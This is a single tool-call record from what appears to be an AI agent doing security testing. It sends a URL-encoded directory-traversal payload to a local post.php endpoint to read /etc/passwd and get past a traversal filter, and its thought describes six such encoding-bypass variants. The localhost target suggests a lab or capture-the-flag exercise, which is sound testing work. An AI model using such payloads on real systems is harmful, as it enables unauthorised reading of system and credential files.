# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 批量发送6种编码绕过载荷测试/post.php?id=参数

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 逐个检查响应体是否包含root:或Directory traversal detected","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"root:","method":"GET","query-params":"id=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"human_readable_thought":"批量发送6种编码绕过载荷测试/post.php?id=参数","identifier":"post_php_traversal_bypass_batch","next_movements":[{"id":"lfi_post_php_bypass","op":"doing"}]}
```

